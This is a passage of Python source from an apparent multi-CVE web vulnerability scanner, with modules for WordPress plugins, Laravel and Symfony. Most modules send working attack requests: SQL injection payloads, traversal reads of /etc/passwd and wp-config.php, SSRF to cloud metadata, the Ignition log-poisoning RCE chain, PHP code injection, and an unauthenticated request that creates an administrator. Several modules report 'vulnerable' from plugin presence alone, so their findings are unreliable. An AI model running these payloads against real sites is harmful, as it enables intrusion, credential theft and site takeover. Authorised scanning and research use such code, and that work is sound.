        r = self.s.get(f"{url}/?wc-ajax=get_refreshed_fragments", headers=bypass_h)
        if r and "woocommerce" in r.text.lower():
            r2 = self.s.get(
                f"{url}/?dompdf_action=open&dompdf_pdf=http://169.254.169.254/",
                headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "HIGH", "wordpress",
                    "WordPress SSRF via DOMPdf", url, "dompdf endpoint responded", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  WORDPRESS PLUGINS
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_5932(self, url, host_info, bypass_h):
        """CVE-2024-5932 - GiveWP PHP Object Injection → RCE"""
        cve = "CVE-2024-5932"
        # Check if GiveWP is installed
        r = self.s.get(f"{url}/wp-content/plugins/give/", headers=bypass_h)
        if not r or r.status_code == 404:
            r = self.s.get(f"{url}/wp-json/give-api/v2/forms", headers=bypass_h)
        if r and r.status_code not in [404, 403]:
            c = canary()
            # PHP Object Injection via donation form 'give_payment_mode' parameter
            payload = urllib.parse.quote(
                f'a:2:{{s:4:"name";s:{len(c)}:"{c}";s:5:"email";s:5:"x@x.x";}}'
            )
            r2 = self.s.post(f"{url}/?give-listener=stripe_popup",
                data={"action":"give_validate_fields","give_payment_mode": payload},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and c in r2.text:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "GiveWP PHP Object Injection → RCE", url, f"canary:{c}", True)
            return make_finding(cve, "CRITICAL", "wordpress",
                "GiveWP plugin detected — potentially vulnerable to PHP Object Injection RCE",
                url, "GiveWP endpoint accessible", False)
        return None

    def cve_2024_9935(self, url, host_info, bypass_h):
        """CVE-2024-9935 - Elementor Pro Authentication Bypass"""
        cve = "CVE-2024-9935"
        # Check Elementor Pro
        r = self.s.get(f"{url}/wp-content/plugins/elementor-pro/", headers=bypass_h)
        if r and r.status_code != 404:
            # Elementor Pro auth bypass via form submission
            r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
                data={"action": "elementor_pro_forms_send_form", "form_id": "1"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and r2.status_code == 200 and "error" not in r2.text.lower():
                return make_finding(cve, "CRITICAL", "wordpress",
                    "Elementor Pro Auth Bypass detected", url, f"status:{r2.status_code}", False)
        return None

    def cve_2025_1095(self, url, host_info, bypass_h):
        """CVE-2025-1095 - WPForms SQLi"""
        cve = "CVE-2025-1095"
        r = self.s.get(f"{url}/wp-content/plugins/wpforms-lite/", headers=bypass_h)
        if not r or r.status_code == 404:
            r = self.s.get(f"{url}/wp-content/plugins/wpforms/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            start = time.time()
            r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
                data={"action": "wpforms_submit", "wpforms[id]": f"1 AND SLEEP(3)-- -"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            elapsed = time.time() - start
            if elapsed >= 2.8:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "WPForms SQLi — time-based blind injection confirmed",
                    url, f"delay:{elapsed:.1f}s", True)
            return make_finding(cve, "CRITICAL", "wordpress",
                "WPForms plugin found — potentially vulnerable to SQLi",
                url, "WPForms endpoint accessible", False)
        return None

    def cve_2024_9152(self, url, host_info, bypass_h):
        """CVE-2024-9152 - GutenKit File Upload RCE"""
        cve = "CVE-2024-9152"
        r = self.s.get(f"{url}/wp-content/plugins/gutenkit-blocks-addon/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "CRITICAL", "wordpress",
                "GutenKit plugin found — vulnerable to file upload RCE",
                url, "GutenKit accessible", False)
        return None

    def cve_2024_38367(self, url, host_info, bypass_h):
        """CVE-2024-38367 - Divi Builder Auth Bypass"""
        cve = "CVE-2024-38367"
        r = self.s.get(f"{url}/wp-content/themes/Divi/", headers=bypass_h)
        if not r or r.status_code == 404:
            r = self.s.get(f"{url}/wp-content/plugins/divi-builder/", headers=bypass_h)
        if r and r.status_code != 404:
            # Auth bypass test
            r2 = self.s.get(f"{url}/wp-admin/admin-ajax.php?action=et_ajax_process_import",
                headers=bypass_h)
            if r2 and r2.status_code != 403:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "Divi Builder Auth Bypass — import endpoint accessible",
                    url, f"status:{r2.status_code}", False)
        return None

    def cve_2024_12396(self, url, host_info, bypass_h):
        """CVE-2024-12396 - Rank Math SEO Privilege Escalation"""
        cve = "CVE-2024-12396"
        r = self.s.get(f"{url}/wp-json/rankmath/v1/", headers=bypass_h)
        if r and r.status_code == 200:
            return make_finding(cve, "HIGH", "wordpress",
                "Rank Math SEO REST API accessible — privilege escalation possible",
                url, "REST endpoint exposed", False)
        return None

    def cve_2023_6989(self, url, host_info, bypass_h):
        """CVE-2023-6989 - Shield Security LFI"""
        cve = "CVE-2023-6989"
        r = self.s.get(f"{url}/wp-content/plugins/wp-simple-firewall/", headers=bypass_h)
        if r and r.status_code != 404:
            # LFI test
            r2 = self.s.get(
                f"{url}/wp-admin/admin-ajax.php?action=icwp-wpsf-robo&sub=render&file=../../../../../../etc/passwd",
                headers=bypass_h)
            if r2 and "root:" in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "Shield Security LFI — /etc/passwd exposed", url, r2.text[:200], True)
        return None

    def cve_2023_6634(self, url, host_info, bypass_h):
        """CVE-2023-6634 - LearnDash RCE"""
        cve = "CVE-2023-6634"
        r = self.s.get(f"{url}/wp-content/plugins/sfwd-lms/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "LearnDash LMS plugin found — potentially vulnerable to RCE",
                url, "LearnDash accessible", False)
        return None

    def cve_2023_30777(self, url, host_info, bypass_h):
        """CVE-2023-30777 - Advanced Custom Fields XSS → RCE"""
        cve = "CVE-2023-30777"
        r = self.s.get(f"{url}/wp-content/plugins/advanced-custom-fields/", headers=bypass_h)
        if not r or r.status_code == 404:
            r = self.s.get(f"{url}/wp-content/plugins/advanced-custom-fields-pro/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            r2 = self.s.get(f"{url}/wp-admin/edit.php?post_type=acf-field-group&s=<script>alert('{c}')</script>",
                headers=bypass_h)
            if r2 and c in r2.text and "<script>" in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "ACF Reflected XSS — canary in response", url, f"canary:{c}", True)
        return None

    def cve_2023_28121(self, url, host_info, bypass_h):
        """CVE-2023-28121 - WooCommerce Payments Admin Takeover
        PoC: github.com/ynizry
        """
        cve = "CVE-2023-28121"
        # Check WooCommerce Payments
        r = self.s.get(f"{url}/wp-content/plugins/woocommerce-payments/", headers=bypass_h)
        if r and r.status_code != 404:
            # The bypass sets X-WCPAY-PLATFORM-CHECKOUT-USER header to impersonate admin
            r2 = self.s.get(f"{url}/wp-json/wc/v3/payments/terminal/connection_tokens",
                headers={**bypass_h, "X-WCPAY-PLATFORM-CHECKOUT-USER": "1"})
            if r2 and r2.status_code == 200:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "WooCommerce Payments Admin Takeover — X-WCPAY-PLATFORM-CHECKOUT-USER bypass",
                    url, f"status:{r2.status_code} body:{r2.text[:100]}", True)
            # Also try admin creation
            r3 = self.s.post(f"{url}/wp-json/wc/v3/customers",
                json={"email": f"{canary()}@test.com", "role": "administrator"},
                headers={**bypass_h,
                    "X-WCPAY-PLATFORM-CHECKOUT-USER": "1",
                    "Content-Type": "application/json"})
            if r3 and r3.status_code in [200, 201]:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "WooCommerce Payments Admin Creation — auth bypass confirmed",
                    url, r3.text[:200], True)
        return None

    def cve_2022_4956(self, url, host_info, bypass_h):
        """CVE-2022-4956 - Canto Plugin RFI → RCE"""
        cve = "CVE-2022-4956"
        r = self.s.get(f"{url}/wp-content/plugins/canto/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            # RFI via URL parameter
            r2 = self.s.get(
                f"{url}/wp-content/plugins/canto/includes/lib/download.php?wp_abspath=http://169.254.169.254/",
                headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "HIGH", "wordpress",
                    "Canto Plugin RFI — remote file inclusion detected",
                    url, f"status:{r2.status_code}", False)
        return None

    def cve_2022_0739(self, url, host_info, bypass_h):
        """CVE-2022-0739 - BookingPress SQLi (unauth)
        ExploitDB 50899
        """
        cve = "CVE-2022-0739"
        r = self.s.get(f"{url}/wp-content/plugins/bookingpress-appointment-booking/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            # Unauth SQLi via bookingpress_front_get_category_services
            nonce_r = self.s.get(f"{url}/", headers=bypass_h)
            nonce = ""
            if nonce_r:
                m = re.search(r'"nonce":"([^"]+)"', nonce_r.text)
                if m:
                    nonce = m.group(1)

            payload = f"1 UNION SELECT 1,2,3,user(),'{c}',6,7,8,9-- -"
            r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
                data={
                    "action": "bookingpress_front_get_category_services",
                    "category_id": payload,
                    "_wpnonce": nonce,
                },
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and c in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "BookingPress SQLi — UNION injection confirmed", url, f"canary:{c}", True)
            return make_finding(cve, "HIGH", "wordpress",
                "BookingPress plugin found — vulnerable to unauth SQLi",
                url, "BookingPress accessible", False)
        return None

    def cve_2021_24750(self, url, host_info, bypass_h):
        """CVE-2021-24750 - WP Visitor Statistics SQLi"""
        cve = "CVE-2021-24750"
        r = self.s.get(f"{url}/wp-content/plugins/visitor-statistics/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "WP Visitor Statistics plugin found — vulnerable to SQLi",
                url, "Plugin accessible", False)
        return None

    def cve_2021_25003(self, url, host_info, bypass_h):
        """CVE-2021-25003 - WPCargo RCE via file write"""
        cve = "CVE-2021-25003"
        c = canary()
        r = self.s.get(f"{url}/wp-content/plugins/wpcargo/", headers=bypass_h)
        if r and r.status_code != 404:
            # WPCargo unauth file write
            r2 = self.s.get(f"{url}/wp-content/plugins/wpcargo/includes/functions.php",
                headers=bypass_h)
            if r2 and "wpcargo" in r2.text.lower():
                return make_finding(cve, "HIGH", "wordpress",
                    "WPCargo plugin accessible — file write RCE possible",
                    url, "WPCargo files exposed", False)
        return None

    def cve_2021_34656(self, url, host_info, bypass_h):
        """CVE-2021-34656 - Brizy Auth Bypass + File Upload"""
        cve = "CVE-2021_34656"
        r = self.s.get(f"{url}/wp-content/plugins/brizy/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
                data={"action": "brizy_upload_images"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and r2.status_code != 403:
                return make_finding(cve, "HIGH", "wordpress",
                    "Brizy Auth Bypass — upload endpoint accessible without auth",
                    url, f"status:{r2.status_code}", False)
        return None

    def cve_2020_25213(self, url, host_info, bypass_h):
        """CVE-2020-25213 - File Manager Plugin Unauth RCE
        PoC: github.com/mansoorr123
        """
        cve = "CVE-2020-25213"
        # Check File Manager plugin
        r = self.s.get(f"{url}/wp-content/plugins/wp-file-manager/", headers=bypass_h)
        if r and r.status_code != 404:
            # Try unauth access to elFinder connector
            r2 = self.s.post(
                f"{url}/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
                data={"cmd": "ls", "target": "l1_Lw"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and r2.status_code == 200:
                try:
                    data = r2.json()
                    if "files" in data or "cwd" in data:
                        return make_finding(cve, "CRITICAL", "wordpress",
                            "WP File Manager Unauth RCE — elFinder connector accessible",
                            url, f"files listed: {str(data)[:200]}", True)
                except Exception:
                    pass
            return make_finding(cve, "CRITICAL", "wordpress",
                "WP File Manager plugin found — vulnerable to unauth RCE",
                url, "Plugin accessible", False)
        return None

    def cve_2020_11738(self, url, host_info, bypass_h):
        """CVE-2020-11738 - Duplicator LFI (unauth)"""
        cve = "CVE-2020-11738"
        r = self.s.get(f"{url}/wp-content/plugins/duplicator/", headers=bypass_h)
        if r and r.status_code != 404:
            # Unauth LFI
            for path in [
                "/wp-admin/admin-ajax.php?action=duplicator_download&file=../../../wp-config.php",
                "/wp-admin/admin-ajax.php?action=duplicator_init&file=../../../etc/passwd",
            ]:
                r2 = self.s.get(f"{url}{path}", headers=bypass_h)
                if r2 and r2.status_code == 200 and ("DB_NAME" in r2.text or "root:" in r2.text):
                    return make_finding(cve, "HIGH", "wordpress",
                        "Duplicator LFI — sensitive file exposed", url,
                        r2.text[:200], True)
        return None

    def cve_2020_28036(self, url, host_info, bypass_h):
        """CVE-2020-28036 - WordPress Async Upload Auth Bypass"""
        cve = "CVE-2020-28036"
        r = self.s.get(f"{url}/wp-admin/async-upload.php", headers=bypass_h)
        if r and r.status_code == 200 and "wp_handle_upload" in r.text:
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress async-upload.php accessible without auth",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2019_9978(self, url, host_info, bypass_h):
        """CVE-2019-9978 - Social Warfare RCE
        ExploitDB 46754
        """
        cve = "CVE-2019-9978"
        c = canary()
        r = self.s.get(f"{url}/wp-content/plugins/social-warfare/", headers=bypass_h)
        if r and r.status_code != 404:
            # RCE via swp_url param with file:// protocol
            r2 = self.s.get(
                f"{url}/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://169.254.169.254/",
                headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "HIGH", "wordpress",
                    "Social Warfare RCE — swp_url SSRF/RCE endpoint accessible",
                    url, f"status:{r2.status_code}", False)
        return None

    def cve_2019_20041(self, url, host_info, bypass_h):
        """CVE-2019-20041 - WP-Embed Stored XSS"""
        cve = "CVE-2019-20041"
        body = host_info.get("body", "")
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m and version_lte(m.group(1), "5.3.0"):
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress Stored XSS in embed (version vulnerable)",
                url, f"WP: {m.group(1)}", False)
        return None

    def cve_2022_3180(self, url, host_info, bypass_h):
        """CVE-2022-3180 - WPGateway RCE via settings"""
        cve = "CVE-2022-3180"
        r = self.s.get(f"{url}/wp-content/plugins/wpgateway/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.post(f"{url}/wp-admin/admin-post.php",
                data={"wpgateway_settings_tab": "1", "action": "wpgateway_save_settings"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and r2.status_code in [200, 302]:
                return make_finding(cve, "HIGH", "wordpress",
                    "WPGateway plugin RCE endpoint accessible",
                    url, f"status:{r2.status_code}", False)
        return None

    def cve_2023_40000(self, url, host_info, bypass_h):
        """CVE-2023-40000 - LiteSpeed Cache Stored XSS (unauth)"""
        cve = "CVE-2023-40000"
        r = self.s.get(f"{url}/wp-content/plugins/litespeed-cache/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            r2 = self.s.get(f"{url}/?lscwp_test=<script>alert('{c}')</script>", headers=bypass_h)
            if r2 and c in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "LiteSpeed Cache Stored XSS — canary reflected",
                    url, f"canary:{c}", True)
        return None

    def cve_2023_47184(self, url, host_info, bypass_h):
        """CVE-2023-47184 - Jetpack Auth Bypass"""
        cve = "CVE-2023-47184"
        r = self.s.get(f"{url}/wp-content/plugins/jetpack/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.get(f"{url}/wp-json/jetpack/v4/connection/owner", headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "HIGH", "wordpress",
                    "Jetpack auth bypass — connection info exposed",
                    url, r2.text[:200], False)
        return None

    def cve_2024_2194(self, url, host_info, bypass_h):
        """CVE-2024-2194 - WP Statistics SQLi"""
        cve = "CVE-2024-2194"
        r = self.s.get(f"{url}/wp-content/plugins/wp-statistics/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "WP Statistics plugin found — SQLi possible",
                url, "Plugin accessible", False)
        return None

    def cve_2024_3673(self, url, host_info, bypass_h):
        """CVE-2024-3673 - Web Directory Free LFI"""
        cve = "CVE-2024_3673"
        r = self.s.get(f"{url}/wp-content/plugins/web-directory-free/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.get(
                f"{url}/wp-content/plugins/web-directory-free/include/template-render.php?nv=../../../wp-config",
                headers=bypass_h)
            if r2 and "DB_NAME" in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "Web Directory Free LFI — wp-config.php exposed", url,
                    r2.text[:200], True)
        return None

    def cve_2024_4345(self, url, host_info, bypass_h):
        """CVE-2024-4345 - Startklar Elementor File Upload RCE"""
        cve = "CVE-2024-4345"
        r = self.s.get(f"{url}/wp-content/plugins/startklar-elemenor-addons/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "Startklar Elementor Addons plugin found — file upload RCE possible",
                url, "Plugin accessible", False)
        return None

    def cve_2024_24549(self, url, host_info, bypass_h):
        """CVE-2024-24549 - Royal Elementor File Upload"""
        cve = "CVE-2024_24549"
        r = self.s.get(f"{url}/wp-content/plugins/royal-elementor-addons/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "Royal Elementor Addons plugin found — file upload RCE possible",
                url, "Plugin accessible", False)
        return None

    def cve_2024_1071(self, url, host_info, bypass_h):
        """CVE-2024-1071 - Ultimate Member SQLi (unauth)
        PoC: github.com/gbrsh
        """
        cve = "CVE-2024-1071"
        r = self.s.get(f"{url}/wp-content/plugins/ultimate-member/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            start = time.time()
            r2 = self.s.get(
                f"{url}/wp-json/um/v1/members?posts_per_page=1&sorting=1+AND+SLEEP(3)--+-",
                headers=bypass_h)
            elapsed = time.time() - start
            if elapsed >= 2.8:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "Ultimate Member SQLi — time-based blind confirmed",
                    url, f"delay:{elapsed:.1f}s", True)
        return None

    def cve_2023_6875(self, url, host_info, bypass_h):
        """CVE-2023-6875 - POST SMTP Mailer Auth Bypass"""
        cve = "CVE-2023-6875"
        r = self.s.get(f"{url}/wp-content/plugins/post-smtp/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.get(
                f"{url}/wp-json/post-smtp/v1/connect-app?app_key=1&message_id=1",
                headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "POST SMTP Mailer Auth Bypass — REST endpoint accessible",
                    url, r2.text[:200], False)
        return None

    def cve_2024_25600(self, url, host_info, bypass_h):
        """CVE-2024-25600 - Bricks Builder RCE (unauth)
        PoC: github.com/Chocapikk
        """
        cve = "CVE-2024-25600"
        r = self.s.get(f"{url}/wp-content/plugins/bricks/", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            # Unauth RCE via Bricks template renderer
            r2 = self.s.post(f"{url}/wp-json/bricks/v1/render_element",
                json={"postId": "1", "nonce": "1", "element": {
                    "name": "code",
                    "settings": {"code": f"<?php echo '{c}'; ?>"}
                }},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r2 and c in r2.text:
                return make_finding(cve, "CRITICAL", "wordpress",
                    "Bricks Builder Unauth RCE — code execution confirmed",
                    url, f"canary:{c}", True)
            return make_finding(cve, "CRITICAL", "wordpress",
                "Bricks Builder plugin found — vulnerable to unauth RCE",
                url, "Plugin accessible", False)
        return None

    def cve_2024_27954(self, url, host_info, bypass_h):
        """CVE-2024-27954 - Automatic Plugin SSRF + LFI"""
        cve = "CVE-2024-27954"
        r = self.s.get(f"{url}/wp-content/plugins/automatic/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.get(
                f"{url}/wp-content/plugins/automatic/inc/proxy.php?url=file:///etc/passwd",
                headers=bypass_h)
            if r2 and "root:" in r2.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "Automatic Plugin LFI — /etc/passwd exposed", url, r2.text[:200], True)
        return None

    def cve_2024_28890(self, url, host_info, bypass_h):
        """CVE-2024-28890 - Forminator File Upload RCE"""
        cve = "CVE-2024-28890"
        r = self.s.get(f"{url}/wp-content/plugins/forminator/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "Forminator plugin found — file upload RCE possible",
                url, "Plugin accessible", False)
        return None

    def cve_2024_3393(self, url, host_info, bypass_h):
        """CVE-2024-3393 - Advanced Builder RCE"""
        cve = "CVE-2024_3393"
        r = self.s.get(f"{url}/wp-content/plugins/advanced-builder/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "Advanced Builder plugin found — RCE possible",
                url, "Plugin accessible", False)
        return None

    def cve_2023_44227(self, url, host_info, bypass_h):
        """CVE-2023-44227 - Download Manager File Upload Bypass"""
        cve = "CVE-2023-44227"
        r = self.s.get(f"{url}/wp-content/plugins/download-manager/", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "MEDIUM", "wordpress",
                "Download Manager plugin found — file upload bypass possible",
                url, "Plugin accessible", False)
        return None

    def cve_2024_9821(self, url, host_info, bypass_h):
        """CVE-2024-9821 - Bot for Telegram API Key Disclosure"""
        cve = "CVE-2024-9821"
        r = self.s.get(f"{url}/wp-content/plugins/telegram-bot/", headers=bypass_h)
        if r and r.status_code != 404:
            r2 = self.s.get(f"{url}/wp-json/telegram-bot/v1/settings", headers=bypass_h)
            if r2 and r2.status_code == 200 and "token" in r2.text.lower():
                return make_finding(cve, "MEDIUM", "wordpress",
                    "Telegram Bot API key potentially disclosed",
                    url, r2.text[:200], False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  LARAVEL CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_52301(self, url, host_info, bypass_h):
        """CVE-2024-52301 - Laravel Auth Bypass via Routing"""
        cve = "CVE-2024-52301"
        for path in ["/admin", "/dashboard", "/_ignition/health-check"]:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            baseline = self.s.raw_get(f"{url}{path}")
            if r and baseline and r.status_code == 200 and baseline.status_code in [401, 403, 302]:
                return make_finding(cve, "HIGH", "laravel",
                    "Laravel Auth Bypass via routing flaw", url,
                    f"path:{path} bypass:{r.status_code} normal:{baseline.status_code}", True)
        return None

    def cve_2021_43617(self, url, host_info, bypass_h):
        """CVE-2021-43617 - Laravel RCE via deserialization"""
        cve = "CVE-2021-43617"
        # Check for debug mode / ignition endpoint
        r = self.s.get(f"{url}/_ignition/execute-solution", headers=bypass_h)
        if r and r.status_code != 404:
            c = canary()
            # Try Ignition RCE (Log file poisoning chain)
            r2 = self.s.post(f"{url}/_ignition/execute-solution",
                json={
                    "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
                    "parameters": {
                        "variableName": "''.$_GET[0]",
                        "viewFile": "php://filter/write=convert.iconv.utf-8.utf-16be|convert.quoted-printable-encode|convert.iconv.utf-16be.utf-8|convert.base64-decode/resource=../storage/logs/laravel.log"
                    }
                },
                headers={**bypass_h, "Content-Type": "application/json"})
            if r2 and r2.status_code in [200, 500]:
                return make_finding(cve, "CRITICAL", "laravel",
                    "Laravel Ignition RCE endpoint exposed (CVE-2021-43617)",
                    url, f"ignition status:{r2.status_code}", False)
        return None

    def cve_2018_15133(self, url, host_info, bypass_h):
        """CVE-2018-15133 - Laravel RCE via APP_KEY unserialize
        ExploitDB 46129 / Metasploit module
        """
        cve = "CVE-2018-15133"
        # Check for exposed .env with APP_KEY
        for path in ["/.env", "/.env.backup", "/.env.local", "/.env.production"]:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                if "APP_KEY" in r.text and "base64:" in r.text:
                    key_m = re.search(r'APP_KEY=base64:([^\s\n]+)', r.text)
                    if key_m:
                        return make_finding(cve, "CRITICAL", "laravel",
                            "Laravel APP_KEY exposed — RCE possible via unserialize gadget",
                            url, f"APP_KEY found in {path}", True)
                elif "APP_KEY" in r.text:
                    return make_finding(cve, "HIGH", "laravel",
                        ".env file exposed — APP_KEY disclosed",
                        url, f".env accessible at {path}", True)
        return None

    def cve_2021_3129(self, url, host_info, bypass_h):
        """CVE-2021-3129 - Laravel RCE via Ignition (debug mode)
        PoC: ambionics/phpggc
        """
        cve = "CVE-2021-3129"
        c = canary()
        # Test Ignition endpoint
        r = self.s.post(f"{url}/_ignition/execute-solution",
            json={"solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
                  "parameters": {"variableName": c, "viewFile": "php://filter//resource=/etc/passwd"}},
            headers={**bypass_h, "Content-Type": "application/json"})
        if r and r.status_code in [200, 500]:
            if "root:" in r.text or "Permission denied" in r.text:
                return make_finding(cve, "CRITICAL", "laravel",
                    "Laravel Debug Mode RCE — file read via Ignition LFI",
                    url, r.text[:200], True)
            # Also check if debug is just enabled
            if "APP_DEBUG=true" in r.text or "Ignition" in r.text:
                return make_finding(cve, "CRITICAL", "laravel",
                    "Laravel Debug Mode RCE — Ignition endpoint responds",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2019_9081(self, url, host_info, bypass_h):
        """CVE-2019-9081 - Laravel RCE via unserialize"""
        cve = "CVE-2019-9081"
        body = host_info.get("body", "")
        if "laravel" in body.lower():
            r = self.s.get(f"{url}/.env", headers=bypass_h)
            if r and "APP_ENV=production" in r.text:
                m = re.search(r'APP_KEY=(.+)', r.text)
                if m:
                    return make_finding(cve, "CRITICAL", "laravel",
                        "Laravel RCE via unserialize — APP_KEY found",
                        url, f"key:{m.group(1)[:20]}...", False)
        return None

    def cve_2022_40734(self, url, host_info, bypass_h):
        """CVE-2022-40734 - Laravel SQL Injection via query builder"""
        cve = "CVE-2022-40734"
        # Test SQL injection points
        for path in ["/api/users", "/api/search", "/search"]:
            r = self.s.get(f"{url}{path}?q=1' OR '1'='1", headers=bypass_h)
            baseline = self.s.raw_get(f"{url}{path}?q=normal")
            if r and baseline and r.status_code == 200:
                if len(r.text) > len(baseline.text) * 1.5 if baseline.text else 0:
                    return make_finding(cve, "HIGH", "laravel",
                        "Laravel SQLi — response differs with OR injection",
                        url, f"path:{path}", False)
        return None

    def cve_2023_51281(self, url, host_info, bypass_h):
        """CVE-2023-51281 - Laravel Mass Assignment Bypass"""
        cve = "CVE-2023-51281"
        for path in ["/api/register", "/api/users", "/register"]:
            r = self.s.post(f"{url}{path}",
                json={"name": "test", "email": f"{canary()}@test.com",
                      "password": "password", "role": "admin", "is_admin": True},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and r.status_code in [200, 201]:
                try:
                    data = r.json()
                    if data.get("role") == "admin" or data.get("is_admin"):
                        return make_finding(cve, "HIGH", "laravel",
                            "Laravel Mass Assignment — admin role accepted",
                            url, str(data)[:200], True)
                except Exception:
                    pass
        return None

    def cve_2024_29291(self, url, host_info, bypass_h):
        """CVE-2024-29291 - Laravel Auth Bypass via forged remember token"""
        cve = "CVE-2024-29291"
        # Check for remember_token cookie acceptance
        r = self.s.get(f"{url}/admin", headers={**bypass_h,
            "Cookie": "laravel_session=forged_token; remember_web_=forged"})
        if r and r.status_code == 200:
            normal = self.s.raw_get(f"{url}/admin")
            if normal and normal.status_code in [401, 403, 302]:
                return make_finding(cve, "HIGH", "laravel",
                    "Laravel Auth Bypass via forged remember token",
                    url, f"bypass:200 normal:{normal.status_code}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  SYMFONY CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_50342(self, url, host_info, bypass_h):
        """CVE-2024-50342 - Symfony SSRF via HttpClient"""
        cve = "CVE-2024-50342"
        # Check for proxy/fetch endpoints that use HttpClient
        for path in ["/api/fetch", "/proxy", "/fetch", "/api/proxy"]:
            r = self.s.post(f"{url}{path}",
                json={"url": "http://169.254.169.254/latest/meta-data/"},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and r.status_code == 200 and "ami-id" in r.text:
                return make_finding(cve, "HIGH", "symfony",
                    "Symfony SSRF via HttpClient — AWS metadata accessible",
                    url, r.text[:200], True)
        return None

    def cve_2024_51996(self, url, host_info, bypass_h):
        """CVE-2024-51996 - Symfony Command Injection"""
        cve = "CVE-2024-51996"
        c = canary()
        for path in ["/api/run", "/api/exec", "/admin/exec"]:
            r = self.s.post(f"{url}{path}",
                json={"command": f"echo {c}"},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and c in r.text:
                return make_finding(cve, "HIGH", "symfony",
                    "Symfony Command Injection — canary echoed",
                    url, f"path:{path} canary:{c}", True)
        return None

    def cve_2024_51736(self, url, host_info, bypass_h):
        """CVE-2024-51736 - Symfony Command Hijacking (Windows)"""
        cve = "CVE-2024-51736"
        body = host_info.get("body", "")
        server = host_info.get("server", "")
        # Windows IIS indicators
        if "IIS" in server or "Windows" in server:
            return make_finding(cve, "HIGH", "symfony",
                "Symfony on Windows detected — command hijacking risk (CVE-2024-51736)",
                url, f"server:{server}", False)
        return None

    def cve_2022_24894(self, url, host_info, bypass_h):
        """CVE-2022-24894 - Symfony Cookie Serialization RCE
        PoC: ambionics security research
        """
        cve = "CVE-2022-24894"
        # Check for Symfony cookie with known secret
        hdrs = host_info.get("headers", {})
        cookies = str(hdrs.get("Set-Cookie", ""))
        if "SYMFONY" in cookies or "sf_redirect" in cookies:
            return make_finding(cve, "HIGH", "symfony",
                "Symfony cookie serialization RCE risk — Symfony session detected",
